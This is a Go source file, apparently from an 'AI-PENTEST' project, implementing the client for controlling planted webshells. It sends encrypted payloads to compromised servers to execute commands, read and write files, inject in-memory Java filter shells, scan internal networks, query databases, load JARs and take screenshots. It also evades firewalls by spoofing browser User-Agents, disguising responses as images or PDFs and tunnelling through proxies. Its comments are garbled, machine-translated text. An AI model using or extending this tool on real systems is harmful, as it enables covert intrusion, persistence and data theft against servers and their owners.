package webshell

// client.go — Webshell HTTP encryptioncommunicationcustomerend（portself AI-PENTEST webshell/client.py）。
// process：build_payload → encoder encryption → POST → decryptionresponse（failedbybrighttextfallback）→ parse。

import (
	"bytes"
	"crypto/tls"
	"encoding/base64"
	"fmt"
	"io"
	"net/http"
	neturl "net/url"
	"strings"
	"time"
	"unicode/utf8"

	"golang.org/x/text/encoding/simplifiedchinese"
)

// Result onesecondarycallreturnofstructuretransformresult（forshould Python parse_response of dict）。
type Result struct {
	OK     bool   `json:"ok"`
	Output string `json:"output"`
	CWD    string `json:"cwd"`
	Data   []byte `json:"-"`
	Error  string `json:"error,omitempty"`
}

// smartDecode Windows intextversioncommandoutput GBK，Linux UTF-8。UTF-8 strict → GBK strict → GBK replace。
func smartDecode(raw []byte) string {
	if len(raw) == 0 {
		return ""
	}
	if utf8.Valid(raw) {
		return string(raw)
	}
	if dec, err := simplifiedchinese.GBK.NewDecoder().Bytes(raw); err == nil {
		return string(dec)
	}
	// GBK replace：one by onebyte尽力solvecode，failedbytereplaceswitch
	var b strings.Builder
	for i := 0; i < len(raw); {
		if raw[i] < 0x80 {
			b.WriteByte(raw[i])
			i++
			continue
		}
		if i+1 < len(raw) {
			if dec, err := simplifiedchinese.GBK.NewDecoder().Bytes(raw[i : i+2]); err == nil {
				b.Write(dec)
				i += 2
				continue
			}
		}
		b.WriteRune('\uFFFD')
		i++
	}
	return b.String()
}

// Parse parse shell response。
func Parse(raw []byte, op string) Result {
	text := smartDecode(raw)
	res := Result{OK: true}

	if op == "test" {
		if strings.Contains(text, PongMarker) {
			after := strings.SplitN(text, PongMarker, 2)[1]
			nonce := after
			if strings.Contains(after, EndMarker) {
				nonce = strings.SplitN(after, EndMarker, 2)[0]
			}
			res.Output = strings.Trim(strings.Trim(strings.TrimSpace(nonce), "_"), "\" ")
			return res
		}
		preview := text
		if len(preview) > 200 {
			preview = preview[:200]
		}
		return Result{OK: false, Error: "no PONG marker in response: " + preview}
	}

	body := text
	if strings.Contains(text, EndMarker) {
		body = strings.SplitN(text, EndMarker, 2)[0]
	}

	if op == "exec" {
		if strings.Contains(body, CWDMarker) {
			parts := strings.SplitN(body, CWDMarker, 2)
			res.Output = strings.TrimRight(strings.TrimRight(parts[0], "\n"), " ")
			cwdTail := ""
			if len(parts) > 1 {
				cwdTail = parts[1]
			}
			if strings.Contains(cwdTail, "__") {
				cwdTail = strings.SplitN(cwdTail, "__", 2)[0]
			}
			res.CWD = strings.TrimSpace(cwdTail)
		} else {
			res.Output = body
		}
		if strings.HasPrefix(res.Output, "ERROR") {
			res.OK = false
			res.Error = strings.TrimSpace(strings.TrimPrefix(strings.TrimPrefix(res.Output, "ERROR"), ":"))
			res.Output = ""
		}
		return res
	}

	stripped := strings.TrimSpace(body)
	if strings.HasPrefix(stripped, "ERROR") {
		res.OK = false
		res.Error = strings.TrimSpace(strings.TrimPrefix(strings.TrimPrefix(stripped, "ERROR"), ":"))
		return res
	}
	res.Output = body

	if op == "read" {
		data, err := base64Decode(stripped)
		if err != nil {
			return Result{OK: false, Error: "base64 decode failed: " + err.Error()}
		}
		res.Data = data
		res.Output = ""
	}
	if op == "list" {
		res.Data = []byte(strings.TrimSpace(stripped))
	}
	return res
}

func base64Decode(s string) ([]byte, error) {
	s = strings.TrimSpace(s)
	if d, err := base64.StdEncoding.DecodeString(s); err == nil {
		return d, nil
	}
	return base64.URLEncoding.DecodeString(s)
}

// Client onesecondaryabilitycommunicationcustomerend（eachsecondarycallcreate，andoriginalimplementonecause）。
type Client struct {
	URL        string
	Password   string
	Encoder    string // raw/aes/xor/form-cmd
	ScriptType string // php/jsp/jspx/asp/aspx/py/node
	Timeout    time.Duration
	VerifyTLS  bool
	Cwd        string
	// ExtraHeaders additionalrequesthead：Header Gate（serviceendgeneratewhencheckoftriggerhead）and UA fakeinstalletc。
	ExtraHeaders map[string]string
	// Proxy outputportproxy URL（socks5:// / http://，empty=straightconnect）。intranettargetplatformnotinintranetwhenuse。
	Proxy string
	// Disguise responsebodyfakeinstallchain：png / pdf / gif，empty=nakedsecrettext。
	// serviceendtoencryptionresultpackageentermergewayallowdevicereturn，thisherefirst剥壳againdecryption。
	Disguise string
	// Carrier payloaddeliveryway：
	//   ""/"script" default，toscriptthissource code（PHP/JS…）sendtoserviceendscriptthisexplaindevice；
	//   "java"      Java dynamicpayload，onlysendbytecode + op + parameter，by JSP carrier defineClass。
	// only whentargetenddeployofis Java dynamiccarrierwhenjustthisset java，elsethenserviceendgettoofisitexplaincannotoftwoentermake。
	Carrier string
}

// useJavaCarrier iselsego Java dynamicpayloaddelivery。
func (c *Client) useJavaCarrier() bool { return c.Carrier == "java" }

// RoundTrip constructbuild payload → encryption往返 → decryptionresponse → parse。
func (c *Client) RoundTrip(op string, params P) (Result, error) {
	if c.useJavaCarrier() {
		return c.roundTripJava(op, params)
	}
	code, err := BuildPayload(c.ScriptType, op, params)
	if err != nil {
		return Result{}, err
	}
	dec, err := c.exchange([]byte(code), 8<<20)
	if err != nil {
		return Result{}, err
	}
	return Parse(dec, op), nil
}

// exchange encryption → send → 剥壳 → decryption，returnwaitparseofbrighttextbyte。
// generalpassscriptthispayload、plugin、Java dynamicpayloadthreeitempathtotaluse，avoidrespectivecopyoneportion
// 「UA/additionalhead/proxy/TLS/timeout」process，alsoletfakeinstallchainanddecryptionfallbackonlyhaveoneplaceimplement。
func (c *Client) exchange(plain []byte, limit int64) ([]byte, error) {
	enc, err := GetEncoder(c.Encoder)
	if err != nil {
		return nil, err
	}
	body, err := enc.Encrypt(plain, c.Password)
	if err != nil {
		return nil, fmt.Errorf("encryptionfailed: %w", err)
	}
	raw, err := c.send(body, limit)
	if err != nil {
		return nil, err
	}
	raw = c.openContainer(raw)
	dec := enc.Decrypt(raw, c.Password)
	// originalimplementagreement：responsepassusuallybrighttext，decryptionfailedas isreturn
	if !strings.Contains(smartDecode(dec), EndMarker) && strings.Contains(smartDecode(raw), EndMarker) {
		dec = raw
	}
	return dec, nil
}

// send POST originalbyteandreadbackresponsebody。
func (c *Client) send(body []byte, limit int64) ([]byte, error) {
	timeout := c.Timeout
	if timeout <= 0 {
		timeout = 30 * time.Second
	}
	tr := &http.Transport{}
	if c.Proxy != "" {
		if pu, perr := neturl.Parse(c.Proxy); perr == nil && pu.Host != "" {
			tr.Proxy = http.ProxyURL(pu)
		}
	}
	if !c.VerifyTLS {
		tr.TLSClientConfig = &tls.Config{InsecureSkipVerify: true} //nolint:gosec // penetrationscenariousuallyseeself签certificate
	}
	cli := &http.Client{Timeout: timeout, Transport: tr}
	req, err := http.NewRequest(http.MethodPost, c.URL, bytes.NewReader(body))
	if err != nil {
		return nil, err
	}
	// correctusuallybrowsedevice UA，avoidby简single WAF 拦
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
	req.Header.Set("Accept", "*/*")
	req.Header.Set("Accept-Language", "en-US,en;q=0.9")
	if enc, e := GetEncoder(c.Encoder); e == nil {
		if ct := enc.ContentType(); ct != "" {
			req.Header.Set("Content-Type", ct)
		}
	}
	for k, v := range c.ExtraHeaders {
		if k != "" && v != "" {
			req.Header.Set(k, v)
		}
	}
	resp, err := cli.Do(req)
	if err != nil {
		return nil, fmt.Errorf("requestfailed: %w", err)
	}
	defer resp.Body.Close()
	raw, err := io.ReadAll(io.LimitReader(resp.Body, limit))
	if err != nil {
		return nil, fmt.Errorf("readresponsefailed: %w", err)
	}
	return raw, nil
}

// openContainer 剥dropresponsebodyoffakeinstalloutside壳。
//
// configuration了 Disguise thenbyconfiguration剥；notconfigurationwhenbyfilesignatureautomaticidentify——connect管do notpersondeployof
// allowdevicetransform shell whennotmust事firstknowuseofwhichitemchain。identifycannotor剥壳failedonelawreturnoriginaltext，
// letaftercontinueof「decryptionfailedbybrighttextfallback」逻辑continuework，will notbecauseisfakeinstallconfigurationwritewrongthenlet shell loseconnect。
func (c *Client) openContainer(raw []byte) []byte {
	name := c.Disguise
	if name == "" {
		name = DetectDisguise(raw)
	}
	if name == "" {
		return raw
	}
	d, err := GetDisguise(name)
	if err != nil || d == nil {
		return raw
	}
	if body, err := d.Unwrap(raw); err == nil {
		return body
	}
	return raw
}

// Test probeconnectpassability。
func (c *Client) Test() (Result, error) { return c.RoundTrip("test", P{}) }

// ExecCmd executioncommand（exec）。
func (c *Client) ExecCmd(cmd string) (Result, error) {
	return c.RoundTrip("exec", P{Cmd: cmd, Cwd: c.Cwd})
}

// ListDir columndirectory。
func (c *Client) ListDir(path string) (Result, error) { return c.RoundTrip("list", P{Path: path}) }

// ReadFile readfile（Data isfilebyte）。
func (c *Client) ReadFile(path string) (Result, error) { return c.RoundTrip("read", P{Path: path}) }

// WriteFile writefile（textthisor base64 twoentermake data）。
func (c *Client) WriteFile(path, content string, b64Data string) (Result, error) {
	return c.RoundTrip("write", P{Path: path, Content: content, B64Data: b64Data})
}

// RoundTripExt pluginoperation往返：ExtBuild constructbuild payload → encryption → parse。
// screenshot 特example：output IMG:<base64>，剥frontsuffixfillenter Data。
func (c *Client) RoundTripExt(op string, p ExtParams) (Result, error) {
	// extensionplugininscriptthiscarrierhereis「serviceendscriptthissource code」，Java carrieronlyrecognizebytecode，sendpassedgoinevitable bad wire magic。
	// canforcompleteofhow manyitem（insideexisthorse/process/network/database/Servlet enumeration/Jar load/screenshot）inpayloadhereuse JDK
	// selfcarry API heavywrite了etcpriceimplement，映射becomepayload op aftergosameonesettransmit；zip/unzip stillisscriptthiscarrier专belong。
	if c.useJavaCarrier() {
		if jop, args, ok := javaExtOp(op, p); ok {
			return c.javaCall(jop, args, op)
		}
		return Result{}, fmt.Errorf("Java carriertemporarynotsupportextensionoperation %q（canuse：memshell*/proc_list/net_scan/net_list/db_exec/db_probe/servlet_list/jar_load/screenshot/zip/unzip）", op)
	}
	code, err := ExtBuild(c.ScriptType, op, p)
	if err != nil {
		return Result{}, err
	}
	dec, err := c.exchange([]byte(code), 32<<20)
	if err != nil {
		return Result{}, err
	}
	res := Parse(dec, op)
	// pluginoutputagreement：non test operationsystemoneby JSON/textthisenter Output；screenshot 剥 IMG: frontsuffix
	if strings.HasPrefix(res.Output, "IMG:") {
		res.Data, _ = base64.StdEncoding.DecodeString(strings.TrimPrefix(res.Output, "IMG:"))
		res.Output = ""
	}
	return res, nil
}

// roundTripJava Java dynamicpayload：compileartifact + op + parameterhitpackagebecome wire → encryption → send。
//
// andscriptthiscarrierof差do notin「sendwhat」：scriptthiscarriersendsource codetotargetendexplaindevice，thishereonlysendbytecode，
// by JSP carrier defineClass afterreflectioncall。therefore op namemust映射become Payload.run knowof
// thatoneset（test→ping etc），cannotdirect透passplatforminsidedepartmentoperationname。
func (c *Client) roundTripJava(op string, params P) (Result, error) {
	if c.ScriptType != "" && c.ScriptType != "jsp" && c.ScriptType != "jspx" {
		return Result{}, fmt.Errorf("Java carrieronlysupport jsp/jspx target（current %s）", c.ScriptType)
	}
	jop, args, err := javaOpArgs(op, params)
	if err != nil {
		return Result{}, err
	}
	return c.javaCall(jop, args, op)
}

// javaCall to「payload op + parameter」hitpackagebecome wire sendoutputgo，by parseOp parsebackshow。
// parseOp useplatformoperationname（test/list/read…），becauseis Parse ofparserulethenbyplatformsemanticdividesend，
// andpayloadinsidedepartment op is ping/list/read thisset，twoonecannot混use。
func (c *Client) javaCall(jop string, args []string, parseOp string) (Result, error) {
	class, err := BuildJavaPayload()
	if err != nil {
		return Result{}, err
	}
	wire, err := BuildJavaWire(javaPayloadClassName, jop, args, class)
	if err != nil {
		return Result{}, err
	}
	dec, err := c.exchange(wire, 32<<20)
	if err != nil {
		return Result{}, err
	}
	res := Parse(dec, parseOp)
	// screenshottwotypecarrierallback IMG:<base64>：剥frontsuffixfill Data，免getfrontendtohow many MB ofstringwhentextthisrender
	if strings.HasPrefix(res.Output, "IMG:") {
		res.Data, _ = base64.StdEncoding.DecodeString(strings.TrimPrefix(res.Output, "IMG:"))
		res.Output = ""
	}
	return res, nil
}

// JavaExtSupported thisplugin op iselsehave Java payloadetcpriceimplement。
// to API/Agent layerdofrontsetinterceptuse——notsupportof op notmustfirstsendone趟requestagainerror。
func JavaExtSupported(op string) bool {
	_, _, ok := javaExtOp(op, ExtParams{})
	return ok
}

// javaExtOp scriptthiscarrierofplugin op → Java payload (op, args)。ok=false tableshowpayloadherenoetcpriceimplement。
//
// insideexisthorseandscriptthiscarrierofimplement差异：that边use Nashorn to JS forimage适allocatebecome Filter，JDK15+ no Nashorn；
// thishereuse Proxy toallowdeviceselfselfof Filter interfacegenerateimplement，thereforenotdependencyscriptthisengine。
func javaExtOp(op string, p ExtParams) (string, []string, bool) {
	switch op {
	case "memshell_add_filter", "memshell":
		return "memshell_inject", []string{p.FilterName, p.GateHeader, p.GateValue, "cmd"}, true
	case "memshell_probe":
		// onlyreportallowdevice/Servlet API/canattemptofinjectionpath，notmoveallowdevice
		return "memshell_probe", nil, true
	case "memshell_list":
		return "memshell_list", nil, true
	case "memshell_del":
		return "memshell_remove", []string{p.FilterName}, true
	case "proc_list":
		// p.Cmd infaceboardhereis「passedfilterclosekeycharacter」：hit PID / commandrow / processnamejustkeep
		return "proc", []string{"list", p.Cmd}, true
	case "net_scan":
		return "net", []string{"scan", p.ScanHost, p.ScanPorts}, true
	case "net_list":
		return "net", []string{"list"}, true
	case "db_exec":
		return "db", []string{p.DBType, p.Host, p.Port, p.User, p.Pass, p.DB, p.SQL, p.JarPath}, true
	case "servlet_list":
		return "servlets", nil, true
	case "jar_load":
		// targetendneed base64；secondcountparameterissavepath，keepemptythenbytargetendtotemporaryfile
		return "jarload", []string{p.JarB64, p.DstPath}, true
	case "screenshot":
		return "shot", nil, true
	case "zip":
		// payloaduse java.util.zip streaminghitpackage，directory递return；dst keepemptybytargetenderror，notinthisground猜
		return "zip", []string{p.SrcPath, p.DstPath}, true
	case "unzip":
		return "unzip", []string{p.SrcPath, p.DstPath}, true
	case "db_probe":
		return "db", []string{"drivers"}, true
	}
	return "", nil, false
}

// javaOpArgs platformoperationname → Payload.run of (op, args)。
func javaOpArgs(op string, p P) (string, []string, error) {
	switch op {
	case "test", "ping":
		return "ping", nil, nil
	case "exec":
		if strings.TrimSpace(p.Cmd) == "" {
			return "", nil, fmt.Errorf("Java carrier: commandisempty")
		}
		if p.Cwd != "" {
			return "exec", []string{p.Cmd, p.Cwd}, nil
		}
		return "exec", []string{p.Cmd}, nil
	case "info":
		return "info", nil, nil
	case "list":
		return "list", []string{p.Path}, nil
	case "read":
		if strings.TrimSpace(p.Path) == "" {
			return "", nil, fmt.Errorf("Java carrier: readneedneedfilepath")
		}
		return "read", []string{p.Path}, nil
	case "write", "write_bin":
		if strings.TrimSpace(p.Path) == "" {
			return "", nil, fmt.Errorf("Java carrier: writeenterneedneedfilepath")
		}
		// uploadgo base64：wire hereis UTF-8 characterstring，twoentermakecontentdirectspellsession损坏
		if p.B64Data != "" {
			return "write", []string{p.Path, p.B64Data, "b64"}, nil
		}
		return "write", []string{p.Path, p.Content}, nil
	case "delete":
		return "delete", []string{p.Path}, nil
	case "rename":
		if strings.TrimSpace(p.NewPath) == "" {
			return "", nil, fmt.Errorf("Java carrier: heavylifenameneedneedtargetpath")
		}
		return "rename", []string{p.Path, p.NewPath}, nil
	case "mkdir":
		return "mkdir", []string{p.Path}, nil
	case "memshell_probe":
		return "memshell_probe", nil, nil
	case "memshell_list":
		return "memshell_list", nil, nil
	case "memshell_remove":
		return "memshell_remove", []string{p.Path}, nil
	}
	return "", nil, fmt.Errorf("Java carriertemporarynotsupportoperation %q（currentsupport test/exec/info/list/read/write/delete/rename/mkdir/memshell）", op)
}
